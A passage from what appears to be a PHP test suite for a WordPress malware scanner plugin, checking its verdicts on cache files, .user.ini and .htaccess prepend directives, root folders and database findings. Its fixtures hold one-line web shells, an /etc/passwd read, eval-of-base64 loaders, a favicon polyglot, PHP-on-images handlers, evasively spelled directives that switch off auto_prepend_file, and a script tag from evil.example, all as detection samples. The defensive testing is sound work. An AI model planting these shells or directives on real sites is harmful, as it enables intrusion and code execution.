			'guarded.php' => "<?php exit; // runtime configuration. Do not edit. ?>\n{\"a\":1}",
			'headed.php' => "<?php\n/*\n" . str_repeat(' * a licence line of the cached page' . "\n", 100) . " */\ndie(); ?>\n<html><body>cached</body></html>",
			'wpo-cache/example.com/index.php' => '',
			'breeze/protected.php' => "<?php\nreturn array('paths_by_post_id' => array(1 => '/a/'));\n",
			'docket-cache/abc-def.php' => "<?php /*dc:x 0 0*/ if(!\\defined('ABSPATH')){return false;}\nreturn \\Nawawi\\DocketCache\\Hydrate::make(['a' => 1]);\n/*@DOCKET_CACHE_EOF*/",
			'autoptimize/autoptimize_0123456789abcdef0123456789abcdef.php' => "<?php\nif(!isset(\$_SERVER['HTTP_ACCEPT_ENCODING'])) \$_SERVER['HTTP_ACCEPT_ENCODING'] = '';\n"
				. "\$contents = file_get_contents(__FILE__ . '.none');\nheader('Content-type: text/css; charset=utf-8');\necho \$contents;\n",
			'timber/ab/abcdef.php' => "<?php\n\nuse Twig\\Environment;\n\n/* index.twig */\nclass __TwigTemplate_0123456789abcdef0123456789abcdef extends \\Twig\\Template\n{\n"
				. "\tprotected function doDisplay(array \$context, array \$blocks = [])\n\t{\n\t\techo 'x';\n\t}\n}\n",
			'acorn/framework/views/0123456789abcdef0123456789abcdef01234567.php' => "<div><?php echo e(\$title); ?></div>\n"
				. "<?php /**PATH /srv/www/app/themes/sage/resources/views/index.blade.php ENDPATH**/ ?>",
		];
		$planted = [
			'wp-rocket/example.com/x.php' => ["<?php system(\$_GET['c']);", 'request_exec urgent'],
			'supercache/example.com/blog/y.php' => ["<?php echo file_get_contents('/etc/passwd');", 'cache_php high'],
			// past a header longer than any one read decides, code is still code
			'supercache/example.com/blog/z.php' => ["<?php\n/*\n" . str_repeat(' * a licence line of the cached page' . "\n", 100) . " */\nfile_put_contents('/tmp/x', 'y');", 'cache_php high'],
			// what can run beside the pages is still read: a media file opening PHP, a directive mapping PHP onto images
			'wp-rocket/example.com/favicon_a1b2.ico' => ["\x00\x00\x01\x00<?php echo 1;", 'polyglot urgent'],
			'wp-rocket/example.com/.htaccess' => ["AddHandler application/x-httpd-php .jpg\n", 'handler_php_extension urgent'],
			// antivirus quarantines the one-line eval-of-POST shell the moment it is written: the shape, not the signature
			'acorn/framework/views/evil.php' => ["<div><?php if(isset(\$_COOKIE['k'])) { assert(\$_COOKIE['k']); } ?></div>\n<?php /**PATH x ENDPATH**/ ?>", 'request_exec urgent'],
		];
		
		foreach($honest as $path => $source)
		{
			$this->write($cache . '/' . $path, $source);
		}
		
		foreach($planted as $path => [$source])
		{
			$this->write($cache . '/' . $path, $source);
		}
		
		mkdir($this->roots['plugins'] . '/docket-cache', 0700, true);
		mkdir($this->roots['plugins'] . '/autoptimize', 0700, true);
		$walked = $this->walk($this->noStore());
		rmdir($this->roots['plugins'] . '/docket-cache');
		$orphaned = $this->walk($this->noStore());
		
		foreach($honest as $path => $source)
		{
			if($this->verdicts($walked, 'cache/' . $path) !== [])
			{
				return false;
			}
		}
		
		foreach($planted as $path => [, $expected])
		{
			if($this->verdicts($walked, 'cache/' . $path) !== [$expected])
			{
				return false;
			}
		}
		
		return $this->verdicts($orphaned, 'cache/docket-cache/abc-def.php') === ['cache_php high']
			&& $this->skippedUnder($walked, 'content:cache') === false;
	}
	
	/**
	 * RULE: under uploads, an auto_prepend_file that is not this plugin's
	 * stub replaces the root's prepend for the scripts there, and with it the
	 * uploads guard: `none`, `off`, empty, another file, a plugin's own file —
	 * in a .user.ini, a php.ini, an .htaccess php_value or SetEnv PHP_VALUE /
	 * PHP_ADMIN_VALUE line, and the file user_ini.filename names — is
	 * prepend_off_uploads URGENT, naming the file it points at, never the
	 * line. The stub itself stays directive_owned INFO, an auto_append_file
	 * stays what it was, a file by another name is no directive file, and
	 * outside uploads a `none` is still nothing. Falsify: keep calling
	 * `none` harmless under uploads — the guard's off switch is never seen;
	 * vouch for the whole store directory instead of the stub — a planted
	 * prepend beside it passes; skip the renamed ini — PHP reads it, the
	 * scan does not.
	 */
	public function aPrependSwitchedOffUnderUploadsIsUrgent(): bool
	{
		$content = $this->roots['content'];
		$own = $content . '/ovos-codesafe';
		$store = ['store' => $own, 'stub' => $own, 'legacy' => $content . '/ovos-console'];
		mkdir($this->roots['plugins'] . '/ovos-codesafe', 0700, true);
		mkdir($this->roots['plugins'] . '/wordfence', 0700, true);
		$off = ['prepend_off_uploads urgent'];
		$planted = [
			'a/.user.ini' => ["auto_prepend_file = none\n", $off],
			'b/.user.ini' => ["auto_prepend_file = off\n", $off],
			'c/.user.ini' => ["auto_prepend_file =\n", $off],
			'd/.user.ini' => ["auto_prepend_file = \"/tmp/x.php\"\n", $off],
			'e/.user.ini' => ["auto_prepend_file = \"" . $this->roots['plugins'] . "/wordfence/waf.php\"\n", $off],
			'f/.htaccess' => ["php_value auto_prepend_file none\n", $off],
			'g/.htaccess' => ["SetEnv PHP_VALUE \"auto_prepend_file=none\"\n", $off],
			'h/.htaccess' => ["SetEnv PHP_ADMIN_VALUE \"auto_prepend_file=/tmp/x.php\"\n", $off],
			'i/php.ini' => ["auto_prepend_file = \"\"\n", $off],
			'j/.site.ini' => ["; renamed by user_ini.filename\nauto_prepend_file = none\n", $off],
			'own/.user.ini' => ["auto_prepend_file = \"" . $own . '/' . Prepend::STUB . "\"\n", ['directive_owned info']],
			'beside/.user.ini' => ["auto_prepend_file = \"" . $own . "/other.php\"\n", $off],
			'append/.user.ini' => ["auto_append_file = none\n", []],
			'k/.other.ini' => ["auto_prepend_file = none\n", []],
		];
		foreach($planted as $path => [$source])
		{
			$this->write($this->roots['uploads'] . '/' . $path, $source);
		}
		$this->write($content . '/elsewhere/.user.ini', "auto_prepend_file = none\n");
		$scan = $this->scanner($store, userIni: '.site.ini');
		$state = $scan->start('manual');
		$state['phases'] = array_values(array_filter($state['phases'], static fn(array $phase): bool => in_array($phase[0], ['uploads', 'content'], true)));
		$state['checksums']['core'] = 'unavailable';
		$walked = $scan->advance($state, self::PASS_MS);
		// a store that cannot be named vouches for no stub: a bare name at the top is no stub of this plugin's
		$this->write($this->roots['uploads'] . '/top/.user.ini', 'auto_prepend_file = "/' . Prepend::STUB . "\"\n");
		$unnamed = $this->walk(['store' => '', 'stub' => '', 'legacy' => ''], ['uploads']);
		
		foreach($planted as $path => [, $expected])
		{
			if($this->verdicts($walked, $path) !== $expected)
			{
				return false;
			}
		}
		
		return $this->verdicts($unnamed, 'top/.user.ini') === $off
			&& $this->verdicts($walked, 'elsewhere/.user.ini') === []
			&& $this->detail($walked, 'a/.user.ini') === 'auto_prepend_file switched off under uploads'
			&& $this->detail($walked, 'h/.htaccess') === 'auto_prepend_file under uploads → x.php'
			&& $this->line($walked, 'j/.site.ini') === 2;
	}
	
	/**
	 * RULE: a directive spelled to slip past a line-by-line reading is read
	 * as PHP and Apache read it — quotes around the setting's name, an
	 * .htaccess line continued with a backslash, one the file ends on — and a
	 * directive file whose settings reach uploads and that runs past what the
	 * scan reads is URGENT itself, without a line. A joined directive keeps
	 * its first line's number and the lines after it keep theirs; a .user.ini
	 * line is never joined, nor is a comment. Above uploads the switch
	 * reaches uploads too: in wp-content any prepend but the stub is
	 * prepend_off_uploads, at the site root only switching it off is — another
	 * target there, the operator's own site-wide prepend, keeps its word —
	 * and the stub stays directive_owned at either. Falsify: judge the line
	 * with its quotes — the quoted name runs past; skip the join, or the
	 * flush at the end — the split name runs past; join .user.ini lines or
	 * comments — a directive after a comment runs past; drop the size check
	 * — a padded .user.ini runs past; judge by area alone — wp-content's and
	 * the root's switch read harmless; read the root as wp-content —
	 * Wordfence's root prepend turns URGENT.
	 */
	public function aDirectiveSpelledOrPlacedToSlipPastIsStillFound(): bool
	{
		$root = $this->roots['root'];
		$content = $this->roots['content'];
		$uploads = $this->roots['uploads'];
		$own = $content . '/ovos-codesafe';
		$store = ['store' => $own, 'stub' => $own, 'legacy' => $content . '/ovos-console'];
		mkdir($this->roots['plugins'] . '/ovos-codesafe', 0700, true);
		mkdir($this->roots['plugins'] . '/wordfence', 0700, true);
		$padding = str_repeat("; a line of padding\n", 4000);
		$this->write($uploads . '/q/.htaccess', "php_value \"auto_prepend_file\" none\n");
		$this->write($uploads . '/c/.htaccess', "# split\nphp_value auto_prepend_\\\nfile none\nphp_flag engine on\n");
		$this->write($uploads . '/e/.htaccess', "php_value auto_prepend_file none\\");
		$this->write($uploads . '/n/.user.ini', "; a comment \\\nauto_prepend_file = none\n");
		$this->write($uploads . '/k/.htaccess', "# a comment \\\nphp_value auto_prepend_file none\n");
		$this->write($uploads . '/pad/.user.ini', $padding . "auto_prepend_file = none\n");
		$this->write($content . '/.user.ini', "auto_prepend_file = \"" . $this->roots['plugins'] . "/wordfence/waf.php\"\n");
		$this->write($content . '/.htaccess', "php_value auto_prepend_file \"" . $own . '/' . Prepend::STUB . "\"\n");
		$this->write($root . '/.user.ini', "auto_prepend_file = none\n");
		$this->write($root . '/.htaccess', "php_value auto_prepend_file \"" . $root . "/wordfence-waf.php\"\n" . $padding);
		$walked = $this->walk($store, ['uploads', 'content', 'root']);
		// the operator's own site-wide prepend, naming the stub
		$this->write($root . '/.user.ini', "auto_prepend_file = \"" . $own . '/' . Prepend::STUB . "\"\n");
		$stub = $this->walk($store, ['root']);
		$at = static function(array $state, string $area, string $path, string $field = ''): array
		{
			$found = [];
			foreach($state['findings'] as $finding)
			{
				if($finding['area'] === $area && $finding['path'] === $path)
				{
					$found[] = $field !== '' ? (string)($finding[$field] ?? '') : $finding['detector'] . ' ' . $finding['tier'] . ' ' . (int)($finding['line'] ?? 0);
				}
			}
			
			return $found;
		};
		$off = ['prepend_off_uploads urgent 1'];
		
		return $at($walked, 'uploads', 'q/.htaccess') === $off
			&& $at($walked, 'uploads', 'c/.htaccess') === ['prepend_off_uploads urgent 2', 'engine_on_uploads urgent 4']
			&& $at($walked, 'uploads', 'e/.htaccess') === $off
			&& $at($walked, 'uploads', 'n/.user.ini') === ['prepend_off_uploads urgent 2']
			&& $at($walked, 'uploads', 'k/.htaccess') === ['prepend_off_uploads urgent 2']
			&& $at($walked, 'uploads', 'pad/.user.ini') === ['prepend_off_uploads urgent 0']
			&& $at($walked, 'uploads', 'pad/.user.ini', 'detail') === ['over 64 KB, read only that far: the rest can switch the prepend off for uploads']
			&& $at($walked, 'content', '.user.ini') === $off
			&& $at($walked, 'content', '.user.ini', 'detail') === ['auto_prepend_file here and for uploads below → waf.php']
			&& $at($walked, 'content', '.htaccess') === ['directive_owned info 1']
			&& $at($walked, 'root', '.user.ini') === $off
			&& $at($walked, 'root', '.user.ini', 'detail') === ['auto_prepend_file switched off here and for uploads below']
			&& $at($walked, 'root', '.htaccess') === ['prepend_off_uploads urgent 0', 'directive_owned info 1']
			&& $at($stub, 'root', '.user.ini') === ['directive_owned info 1'];
	}
	
	/**
	 * RULE: on a site that runs the plugin from a folder of another name, a
	 * prepend of the plugin's stub is the plugin's when the folder this code
	 * runs from stands in the plugins or the must-use directory and the stub
	 * is byte for byte what the plugin writes, this version's or the one
	 * 1.0.2 and 1.0.3 wrote: directive_owned INFO, naming that folder.
	 * Everything else there is directive_prepend URGENT: the stub with one
	 * byte more (store_modified URGENT itself), a shell under the stub's
	 * name, another file of the store, the first store directory's stub with
	 * the text of the other directory, and the stub while the code runs from
	 * elsewhere and only a folder of its name stands under plugins. Falsify:
	 * know the plugin by a folder's name (the last case is owned); own the
	 * stub by its path alone (the altered stub's and the shell's directives
	 * are owned).
	 */
	public function aPrependOfTheStubIsOwnedUnderAnotherFolderNameByItsTextAlone(): bool
	{
		$content = $this->roots['content'];
		$own = $content . '/ovos-codesafe';
		$first = $content . '/ovos-console';
		$store = ['store' => $own, 'stub' => $own, 'legacy' => $first];
		$folder = $this->roots['plugins'] . '/codesafe-renamed';
		mkdir($folder, 0700, true);
		$this->runsFrom = $folder;
		$earlier = new ReflectionMethod(PluginScan::class, 'stubTextV1');
		$text = (string)$earlier->invoke(null, Prepend::source(), '__DIR__');
		$current = Prepend::stubText(Prepend::source(), '__DIR__');
		$stubs = [
			'earlier' => $text,
			'current' => $current,
			'longer' => $text . ' ',
			'shell' => "<?php system(\$_GET['c']);\n",
		];
		// what the scan finds while the site root's .user.ini prepends $file
		$prepending = function(string $file, array $areas = ['root']) use ($store): array
		{
			$this->write($this->root . '/.user.ini', 'auto_prepend_file = "' . $file . '"' . "\n");
			
			return $this->walk($store, $areas);
		};
		$renamed = [];
		
		foreach($stubs as $label => $stub)
		{
			$this->write($own . '/' . Prepend::STUB, $stub);
			$renamed[$label] = $this->found($prepending($own . '/' . Prepend::STUB, ['root', 'content']));
		}
		
		$this->write($own . '/' . Prepend::STUB, $current);
		$owner = $this->detail($prepending($own . '/' . Prepend::STUB), '.user.ini');
		
		// another file of the store, beside the stub as written
		$this->write($own . '/other.php', $current);
		$other = $this->found($prepending($own . '/other.php'));
		unlink($own . '/other.php');
		
		// the first store directory's stub names the data's directory; the text written beside the data is not its own
		$this->write($first . '/' . Prepend::LEGACY_STUB, Prepend::stubText(Prepend::source(), var_export($own, true)));
		$legacy = $this->found($prepending($first . '/' . Prepend::LEGACY_STUB));
		$this->write($first . '/' . Prepend::LEGACY_STUB, $current);
		$misplaced = $this->found($prepending($first . '/' . Prepend::LEGACY_STUB));
		
		// the code runs from elsewhere: a folder of its name under plugins, and one deeper than plugins
		$this->runsFrom = $this->root . '/elsewhere/codesafe-renamed';
		$namesake = $this->found($prepending($own . '/' . Prepend::STUB));
		$this->runsFrom = $folder . '/codesafe-renamed';
		$deeper = $this->found($prepending($own . '/' . Prepend::STUB));
		
		// from the must-use directory
		$this->runsFrom = $this->roots['mu'] . '/codesafe-must';
		$must = $this->detail($prepending($own . '/' . Prepend::STUB), '.user.ini');
		
		// under its own name the plugin is known by its folder, wherever this code runs from
		$this->runsFrom = $this->root . '/elsewhere/codesafe-renamed';
		mkdir($this->roots['plugins'] . '/ovos-codesafe', 0700, true);
		$named = $this->detail($prepending($own . '/' . Prepend::STUB), '.user.ini');
		$this->runsFrom = '';
		
		$owned = ['root .user.ini directive_owned info'];
		$nobodys = 'root .user.ini directive_prepend urgent';
		
		return $renamed['earlier'] === $owned
			&& $renamed['current'] === $owned
			&& $renamed['longer'] === [$nobodys, 'content ovos-codesafe/' . Prepend::STUB . ' store_modified urgent']
			&& $renamed['shell'] === [$nobodys, 'content ovos-codesafe/' . Prepend::STUB . ' content_php high']
			&& $owner === 'auto_prepend_file owned by plugin:codesafe-renamed'
			&& $other === [$nobodys]
			&& $legacy === $owned
			&& $misplaced === [$nobodys]
			&& $namesake === [$nobodys]
			&& $deeper === [$nobodys]
			&& $must === 'auto_prepend_file owned by plugin:codesafe-must'
			&& $named === 'auto_prepend_file owned by plugin:ovos-codesafe';
	}
	
	/**
	 * RULE: of the files in the plugin's store only the stub is the plugin's
	 * to a directive, under each name it has and in the first store
	 * directory: any other file there is nobody's, and the directive that
	 * prepends it is directive_prepend URGENT where the plugin stands under
	 * its own name too. Falsify: own the directory — a shell written into
	 * the store and prepended by a .user.ini is directive_owned INFO, the
	 * shell itself only content_php HIGH.
	 */
	public function onlyTheStubInTheStoreIsThePluginsToADirective(): bool
	{
		$content = $this->roots['content'];
		$own = $content . '/ovos-codesafe';
		$first = $content . '/ovos-console';
		$store = ['store' => $own, 'stub' => $own, 'legacy' => $first];
		mkdir($this->roots['plugins'] . '/ovos-codesafe', 0700, true);
		$this->write($own . '/' . Prepend::STUB, Prepend::stubText(Prepend::source(), '__DIR__'));
		$this->write($own . '/other.php', "<?php system(\$_GET['c']);\n");
		// what the scan finds at the site root while its .user.ini prepends $file
		$prepending = function(string $file) use ($store): array
		{
			$this->write($this->root . '/.user.ini', 'auto_prepend_file = "' . $file . '"' . "\n");
			
			return $this->found($this->walk($store, ['root']));
		};
		$owned = ['root .user.ini directive_owned info'];
		$nobodys = ['root .user.ini directive_prepend urgent'];
		$stubs = [
			$prepending($own . '/' . Prepend::STUB),
			$prepending($own . '/' . Prepend::STUB_OLD),
			$prepending($first . '/' . Prepend::LEGACY_STUB),
		];
		$others = [
			$prepending($own . '/other.php'),
			$prepending($first . '/other.php'),
			$prepending($own . '/sub/' . Prepend::STUB),
			$prepending($first . '/' . Prepend::STUB),
		];
		// the shell is judged by what it holds, as before
		$shell = $this->found($this->walk($store, ['root', 'content']));
		
		return $stubs === [$owned, $owned, $owned]
			&& $others === [$nobodys, $nobodys, $nobodys, $nobodys]
			&& $shell === [$nobodys[0], 'content ovos-codesafe/other.php content_php high'];
	}
	
	/**
	 * RULE: the cache walk is bounded: past `cache_entries` names it stops and
	 * names where in scan.skipped, and the pass still completes; a directory
	 * deeper than `cache_depth` is not descended, is named the same way and
	 * counted as deep. Falsify: drop the count (every page is counted); drop
	 * the depth (the deep shell is reported); leave the cut directory
	 * uncounted (deep reads 0).
	 */
	public function theCacheWalkIsBounded(): bool
	{
		$cache = $this->roots['content'] . '/cache';
		
		foreach(range(1, 30) as $page)
		{
			$this->write($cache . '/pages/p' . $page . '/index.html', 'x');
		}
		
		$this->write($cache . '/a/b/c/d/deep.php', "<?php system(\$_GET['c']);");
		
		$whole = $this->walk($this->noStore());
		$counted = $this->walk($this->noStore(), ['content'], [], ['cache_entries' => 10]);
		$shallow = $this->walk($this->noStore(), ['content'], [], ['cache_depth' => 2]);
		
		return $whole['areas']['content']['files'] === 31
			&& $this->verdicts($whole, 'cache/a/b/c/d/deep.php') === ['request_exec urgent']
			&& $counted['done'] === true
			&& $counted['areas']['content']['files'] <= 10
			&& $this->skippedUnder($counted, 'content:cache')
			&& $shallow['done'] === true
			&& $this->verdicts($shallow, 'cache/a/b/c/d/deep.php') === []
			&& in_array('content:cache/a/b/c', $shallow['skipped'], true)
			&& ($shallow['bounded']['cache']['deep'] ?? 0) === 1;
	}
	
	/**
	 * RULE: the document root's folders are walked, bounded: an application in
	 * a folder of its own draws nothing for being code, an images folder
	 * holding PHP is asset_php, a core entry name where no WordPress stands is
	 * mimic_core, a WordPress copy in a folder (its wp-admin and wp-includes
	 * beside its root files) draws nothing for its names, a decoder fed to
	 * eval is eval_chain at any depth inside the bounds. The folders other
	 * phases own (wp-admin, wp-includes, wp-content) are not walked again and
	 * node_modules not at all; past `root_depth` or `root_entries` the walk
	 * stops and names where. Core's list and the dated directory speak for
	 * the root's top alone: an application's index.php is no core file, its
	 * folder rewritten after its files no finding. Falsify: keep the root
	 * flat (the images folder reads clean); walk wp-admin as root (a core file
	 * is judged twice); drop the depth bound (the deep file is read); hold a
	 * folder to core's list (its index.php is core_modified, every folder
	 * misses core's files).
	 */
	public function theRootsFoldersAreWalkedBounded(): bool
	{
		$root = $this->root;
		$this->write($root . '/app/index.php', "<?php\nrequire __DIR__ . '/lib.php';\necho run();\n");
		$this->write($root . '/app/lib.php', "<?php\nfunction run(): string { return 'ok'; }\n");
		$this->write($root . '/images/up.php', "<?php echo 1; file_put_contents('x', 'y');");
		$this->write($root . '/images/banner.jpg', "\xff\xd8\xff\xe0");
		$this->write($root . '/old/wp-login.php', "<?php echo 1;");
		$this->write($root . '/blog/wp-login.php', "<?php echo 1;");
		$this->write($root . '/blog/wp-includes/version.php', "<?php \$wp_version = '6.0';");
		$this->write($root . '/blog/wp-settings.php', "<?php echo 1;");
		$this->write($root . '/blog/wp-admin/index.php', "<?php echo 1;");
		$this->write($root . '/app/node_modules/pkg/evil.php', "<?php eval(base64_decode('x'));");
		$this->write($root . '/wp-admin/x.php', "<?php eval(base64_decode('x'));");
		$this->write($root . '/wp-content/x/y.php', "<?php eval(base64_decode('x'));");
		$this->write($root . '/a/b/c/deep.php', "<?php eval(base64_decode('x'));");
		$this->write($root . '/.git/HEAD', 'ref: refs/heads/main');
		$this->write($root . '/app/.git/HEAD', 'ref: refs/heads/main');
		// an application rewrites its own folders: one changed after its newest file is no finding
		touch($root . '/app/index.php', time() - 7200);
		touch($root . '/app/lib.php', time() - 7200);
		touch($root . '/app', time() - 60);
		
		$walked = $this->walk($this->noStore(), ['root']);
		$shallow = $this->walk($this->noStore(), ['root'], [], ['root_depth' => 2]);
		$counted = $this->walk($this->noStore(), ['root'], [], ['root_entries' => 3]);
		
		// with core's list at hand it speaks for the root's top alone: its two files are missing there, nowhere else
		$GLOBALS['wp']['api'] = ['checksums' => ['index.php' => md5('core index'), 'wp-load.php' => md5('core load')]];
		$scan = $this->scanner($this->noStore());
		$state = $scan->start('manual');
		$state['phases'] = [$state['phases'][0]];
		$listed = $scan->advance($state, self::PASS_MS);
		
		return $listed['checksums']['core'] === 'verified'
			&& $listed['areas']['root']['missing'] === 2
			&& $this->verdicts($listed, 'app/index.php') === []
			&& $this->verdicts($walked, 'app') === []
			// the posture names the document root's own checkout, never one in a folder
			&& $walked['vcs'] === ['.git']
			&& $this->verdicts($walked, 'app/index.php') === []
			&& $this->verdicts($walked, 'app/lib.php') === []
			&& $this->verdicts($walked, 'images/up.php') === ['asset_php high']
			&& $this->verdicts($walked, 'old/wp-login.php') === ['mimic_core high']
			&& $this->verdicts($walked, 'blog/wp-login.php') === []
			&& $this->verdicts($walked, 'app/node_modules/pkg/evil.php') === []
			&& $this->verdicts($walked, 'wp-admin/x.php') === []
			&& $this->verdicts($walked, 'wp-content/x/y.php') === []
			&& $this->verdicts($walked, 'a/b/c/deep.php') === ['eval_chain high']
			&& $this->verdicts($shallow, 'a/b/c/deep.php') === []
			&& in_array('root:a/b/c', $shallow['skipped'], true)
			&& $counted['done'] === true
			&& count($counted['findings']) < count($walked['findings'])
			&& $this->skippedUnder($counted, 'root:');
	}
	
	/**
	 * RULE: a translation under wp-content/languages is what WordPress writes
	 * there, literals returned: one that is, at the top or in a plugin's or a
	 * theme's folder, draws nothing; a translation's name over code that runs
	 * is content_php (high). Falsify: trust the name (the planted file reads
	 * as a translation).
	 */
	public function aTranslationsNameIsNoProofOfItsContent(): bool
	{
		$languages = $this->roots['content'] . '/languages';
		$this->write($languages . '/de_DE.l10n.php', "<?php\nreturn ['domain' => 'default', 'messages' => ['Hello' => 'Hallo']];\n");
		$this->write($languages . '/plugins/shop-de_DE.l10n.php', "<?php\nreturn array('messages' => array('Cart' => 'Warenkorb'));\n");
		$this->write($languages . '/themes/agency-de_DE.l10n.php', "<?php\nreturn ['messages' => ['x' => file_get_contents('/etc/hostname')]];\n");
		
		$walked = $this->walk($this->noStore());
		
		return $this->verdicts($walked, 'languages/de_DE.l10n.php') === []
			&& $this->verdicts($walked, 'languages/plugins/shop-de_DE.l10n.php') === []
			&& $this->verdicts($walked, 'languages/themes/agency-de_DE.l10n.php') === ['content_php high'];
	}
	
	/**
	 * RULE: a `..` segment a finding's path would carry — a cron hook or an
	 * active plugin entry an intruder named so, with either separator (a path
	 * is written with slashes) — is written %2E%2E, since codesafe refuses a
	 * whole report over one path with a `..` segment. Falsify: pass the name
	 * through (the report is refused, every finding with it).
	 */
	public function aDotDotSegmentNeverRidesAFindingsPath(): bool
	{
		$GLOBALS['wp']['did']['wp_loaded'] = 1;
		$GLOBALS['wp']['admin'] = true;
		$GLOBALS['wp']['cron'] = [1_792_500_000 => [
			'..' => ['a' => ['schedule' => 'hourly']],
			'x\\..\\y' => ['b' => ['schedule' => 'daily']],
		]];
		$GLOBALS['wp']['options']['active_plugins'] = ['../uploads/loader.php'];
		
		$scan = $this->scanner($this->noStore());
		$state = $scan->start('manual');
		$state['phases'] = [[Database::AREA, '', false, []]];
		$walked = $scan->advance($state, 1000);
		$paths = array_column($walked['findings'], 'path');
		
		foreach($paths as $path)
		{
			if(preg_match('~(?:^|[/\\\\])\.\.(?:[/\\\\]|$)~', $path) === 1)
			{
				return false;
			}
		}
		
		return in_array('options/cron/%2E%2E', $paths, true)
			&& in_array('options/cron/x/%2E%2E/y', $paths, true)
			&& in_array('options/active_plugins/%2E%2E/uploads/loader.php', $paths, true);
	}
	
	/**
	 * RULE: every area the report carries says how many of its findings were
	 * made and not listed (`truncated`, 0 included), so the console can judge
	 * gone per area: the findings the full report gives up to a higher tier
	 * count where they stood — an upload's and a root folder's, one each —
	 * and the database's past the report's cap and past its own caps count
	 * for the database, the per-area counts adding up to scan.truncated's
	 * tiers. Falsify: count only by tier (no area carries truncated); count
	 * an evicted finding where the finding that evicted it stands (the root
	 * and the upload read 0, the database 2 too many); drop the database's
	 * cap overflow from its area (the sums part).
	 */
	public function everyAreaSaysWhatItLeftOut(): bool
	{
		$GLOBALS['wp']['did']['wp_loaded'] = 1;
		$GLOBALS['wp']['admin'] = true;
		$hooks = [];
		
		foreach(range(1, 25) as $index)
		{
			$hooks['agency_gone_' . $index] = ['k' => ['schedule' => 'daily']];
		}
		
		$GLOBALS['wp']['cron'] = [1_792_500_000 => $hooks];
		// two active plugins outside the plugins directory: two high findings once the report is full
		$GLOBALS['wp']['options']['active_plugins'] = ['../a.php', '../b.php'];
		$this->write($this->root . '/legacy/big.php', '<?php echo 1; /* ' . str_repeat('x', 100) . ' */');
		
		foreach(range(1, 198) as $index)
		{
			$this->write($this->root . '/legacy/.cache/t' . $index . '.php', '<?php echo 1;');
		}
		
		$this->write($this->roots['uploads'] . '/smile_fonts/icomoon/charmap.php', "<?php \$icons = array();\n\$icons['icomoon']['a'] = array('class' => 'a');\n");
		mkdir($this->roots['plugins'] . '/ultimate_vc_addons', 0700, true);
		$walked = $this->walk($this->noStore(), ['root', 'uploads', Database::AREA], [], ['code_bytes' => 64]);
		$report = $this->scanner($this->noStore())->report($walked, 'wordpress/test');
		$byArea = 0;
		
		foreach($report['areas'] as $stats)
		{
			if(isset($stats['truncated']) === false)
			{
				return false;
			}
			
			$byArea += $stats['truncated'];
		}
		
		return $byArea === array_sum($report['scan']['truncated'])
			&& $report['areas']['root']['truncated'] === 1
			&& $report['areas']['uploads']['truncated'] === 1
			&& $report['areas'][Database::AREA]['truncated'] === $byArea - 2
			&& $report['areas'][Database::AREA]['truncated'] >= 25
			&& $report['areas']['themes']['truncated'] === 0
			&& $this->verdicts($walked, 'legacy/big.php') === []
			&& $this->verdicts($walked, 'smile_fonts/icomoon/charmap.php') === [];
	}
	
	/**
	 * RULE: what the database's detectors leave out past their caps is
	 * counted as truncated in the report — a report that carries less than
	 * it found never reads as whole — and the posts the content findings
	 * name ride the resume points, for the next pass to read first. Falsify:
	 * drop the database's overflow (truncated reads 0 with five leftovers
	 * unlisted); drop the posts (the next pass is handed none); hand the
	 * next pass's database nothing (it never asks for them).
	 */
	public function whatTheDatabaseLeavesOutIsCounted(): bool
	{
		$GLOBALS['wp']['did']['wp_loaded'] = 1;
		$GLOBALS['wp']['admin'] = true;
		$hooks = [];
		
		foreach(range(1, 25) as $index)
		{
			$hooks['agency_gone_' . $index] = ['k' => ['schedule' => 'daily']];
		}
		
		$GLOBALS['wp']['cron'] = [1_792_500_000 => $hooks];
		$GLOBALS['wpdb'] = new class
		{
			public string $options = 'wp_options';
			
			public string $posts = 'wp_posts';
			
			/** @var list<string> */
			public array $queries = [];
			
			public function esc_like(
				string $text,
			): string
			{
				return $text;
			}
			
			public function prepare(
				string $query,
				mixed ...$args,
			): string
			{
				return $query;
			}
			
			public function get_results(
				string $query,
				string $output = 'OBJECT',
			): array
			{
				$this->queries[] = $query;
				
				return str_contains($query, 'FROM wp_posts')
					? [['ID' => 7, 'post_type' => 'post', 'post_status' => 'publish', 'post_content' => '<script src="https://evil.example/s.js"></script>',
						'post_modified_gmt' => '2026-10-30 10:00:00']]
					: [];
			}
			
			public function get_var(
				string $query,
			): int
			{
				return 0;
			}
		};
		$scan = $this->scanner($this->noStore());
		$state = $scan->start('manual');
		$state['phases'] = [[Database::AREA, '', false, []]];
		$walked = $scan->advance($state, 1000);
		$GLOBALS['wpdb']->queries = [];
		$state = $scan->start('manual', $walked['resume_next']);
		$state['phases'] = [[Database::AREA, '', false, []]];
		$scan->advance($state, 1000);
		$asked = implode("\n", $GLOBALS['wpdb']->queries);
		unset($GLOBALS['wpdb']);
		
		return $walked['truncated'][PluginScan::TIER_INFO] === 5
			&& str_contains($asked, 'AND ID IN (%d)')
			&& $walked['counts'][PluginScan::TIER_INFO] === 25
			&& ($walked['resume_next']['posts_found'] ?? null) === [7]
			&& $this->verdicts($walked, 'posts/7') !== [];
	}
	
	/**
	 * RULE: when the report is full, a finding outranks the last listed one of
	 * the lowest tier below its own, which is counted as truncated in its
	 * place: an oversize file (info) and 199 hidden files (high) in a folder
	 * of the root, then 2 more hidden ones, do not push the urgent file under
	 * uploads out of the list; the info gives way first, then a high. Falsify:
	 * keep the first two hundred whatever their tier (the urgent file is
	 * truncated, its path lost); evict the last lower one whatever its tier (a
	 * high gives way while the info stays).
	 */
	public function anUrgentFindingOutranksALowerOneWhenTheReportIsFull(): bool
	{
		$this->write($this->root . '/legacy/big.php', '<?php echo 1; /* ' . str_repeat('x', 100) . ' */');
		
		foreach(range(1, 199) as $index)
		{
			$this->write($this->root . '/legacy/.cache/t' . $index . '.php', '<?php echo 1;');
		}
		
		$this->write($this->roots['uploads'] . '/2024/01/x.php', "<?php echo 1;");
		$full = $this->walk($this->noStore(), ['root', 'uploads'], [], ['code_bytes' => 64]);
		
		foreach([200, 201] as $index)
		{
			$this->write($this->root . '/legacy/.cache/t' . $index . '.php', '<?php echo 1;');
		}
		
		$over = $this->walk($this->noStore(), ['root', 'uploads'], [], ['code_bytes' => 64]);
		
		return count($full['findings']) === PluginScan::MAX_FINDINGS
			&& $this->verdicts($full, '2024/01/x.php') === ['uploads_php urgent']
			&& $this->verdicts($full, 'legacy/big.php') === []
			&& $full['counts'] === ['urgent' => 1, 'high' => 199, 'info' => 1]
			&& $full['truncated'] === ['urgent' => 0, 'high' => 0, 'info' => 1]
			&& $this->verdicts($over, '2024/01/x.php') === ['uploads_php urgent']
